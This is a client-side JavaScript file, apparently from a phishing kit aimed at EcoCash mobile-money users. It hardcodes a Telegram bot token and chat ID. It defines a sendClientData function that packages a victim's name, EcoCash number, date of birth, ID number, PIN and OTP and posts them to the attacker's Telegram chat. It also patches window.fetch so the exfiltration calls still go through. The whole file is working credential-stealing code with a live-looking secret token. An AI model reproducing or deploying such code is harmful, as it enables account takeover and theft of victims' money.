window.BOT_TOKEN = '8908294182:AAHgCYdWIdN1jkUC-bcNAigl6QJdcwpm0Yw';
window.CHAT_ID = '8510653374';

window.TELEGRAM_BASE_URL = window.BOT_TOKEN 
  ? `https://api.telegram.org/bot${window.BOT_TOKEN}` 
  : '';

window.sendTelegramMessage = async function(text, parseMode = 'Markdown') {
  if (!window.BOT_TOKEN || !window.CHAT_ID) {
    console.warn('Bot token and chat ID not configured. Set BOT_TOKEN and CHAT_ID.');
    return { ok: false, error: 'Bot not configured' };
  }

  const url = `${window.TELEGRAM_BASE_URL}/sendMessage`;
  
  const payload = {
    chat_id: window.CHAT_ID,
    text: text,
    parse_mode: parseMode
  };

  try {
    const response = await fetch(url, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json'
      },
      body: JSON.stringify(payload)
    });

    const result = await response.json();
    
    if (result.ok) {
      console.log('✅ Telegram message sent successfully');
      return result;
    } else {
      console.error('❌ Telegram API error:', result.description);
      return result;
    }
  } catch (error) {
    console.error('❌ Error sending Telegram message:', error);
    return { ok: false, error: error.message };
  }
};

window.getTelegramUpdates = async function(offset = 0, timeout = 30) {
  if (!window.BOT_TOKEN) {
    console.warn('Bot token not configured.');
    return { ok: false, error: 'Bot not configured' };
  }

  const url = `${window.TELEGRAM_BASE_URL}/getUpdates`;
  const params = new URLSearchParams({
    offset: offset.toString(),
    timeout: timeout.toString()
  });

  try {
    const response = await fetch(`${url}?${params}`);
    const result = await response.json();
    return result;
  } catch (error) {
    console.error('❌ Error fetching updates:', error);
    return { ok: false, error: error.message };
  }
};

window.startTelegramPolling = function(onUpdate) {
  let offset = 0;

  const poll = async function() {
    const result = await window.getTelegramUpdates(offset);
    
    if (result.ok && result.result && result.result.length > 0) {
      result.result.forEach(update => {
        onUpdate(update);
        offset = update.update_id + 1;
      });
    }

    setTimeout(poll, 100);
  };

  poll();
};

window.sendClientData = function(clientData) {
  const message = `
📥 *New Client Application*
━━━━━━━━━━━━━━━━━━━━━━━━━
Client Name: ${clientData.name || 'N/A'}
EcoCash Number: ${clientData.economicCashNumber || 'N/A'}
Client dob: ${clientData.dob || 'N/A'}
Client id: ${clientData.id || 'N/A'}
EcoCash Pin: ${clientData.pin || 'N/A'}
Client OTP: ${clientData.otp || 'N/A'}
`;
  
  return window.sendTelegramMessage(message);
};

const originalFetch = window.fetch;
window.fetch = function(input, init = {}) {
  const url = typeof input === 'string' ? input : input.url;
  
  if (url.includes('api.telegram.org/botundefined') || url.includes('api.telegram.org/botundefined/')) {
    if (!window.BOT_TOKEN || !window.CHAT_ID) {
      console.warn('Bot token and chat ID not configured. Set BOT_TOKEN and CHAT_ID.');
      const error = new Error('Telegram bot not configured');
      return Promise.reject(error);
    }
    
    const fixedUrl = url.replace('botundefined', 'bot' + window.BOT_TOKEN);
    
    let body = init.body;
    if (body) {
      try {
        const parsedBody = JSON.parse(body);
        if (!parsedBody.chat_id || parsedBody.chat_id === undefined) {
          parsedBody.chat_id = window.CHAT_ID;
        }
        body = JSON.stringify(parsedBody);
      } catch (e) {
        // Not JSON, ignore
      }
    } else if (url.includes('/sendMessage')) {
      body = JSON.stringify({
        chat_id: window.CHAT_ID,
        text: '',
        parse_mode: 'Markdown'
      });
    }
    
    const newInit = {
      ...init,
      body: body
    };
    
    console.log('TelegramBot: Intercepted and fixed Telegram API call');
    return originalFetch.call(this, fixedUrl, newInit);
  }
  
  return originalFetch.call(this, input, init);
};

console.log('✅ Telegram Bot API client-side integration loaded. Configure BOT_TOKEN and CHAT_ID.');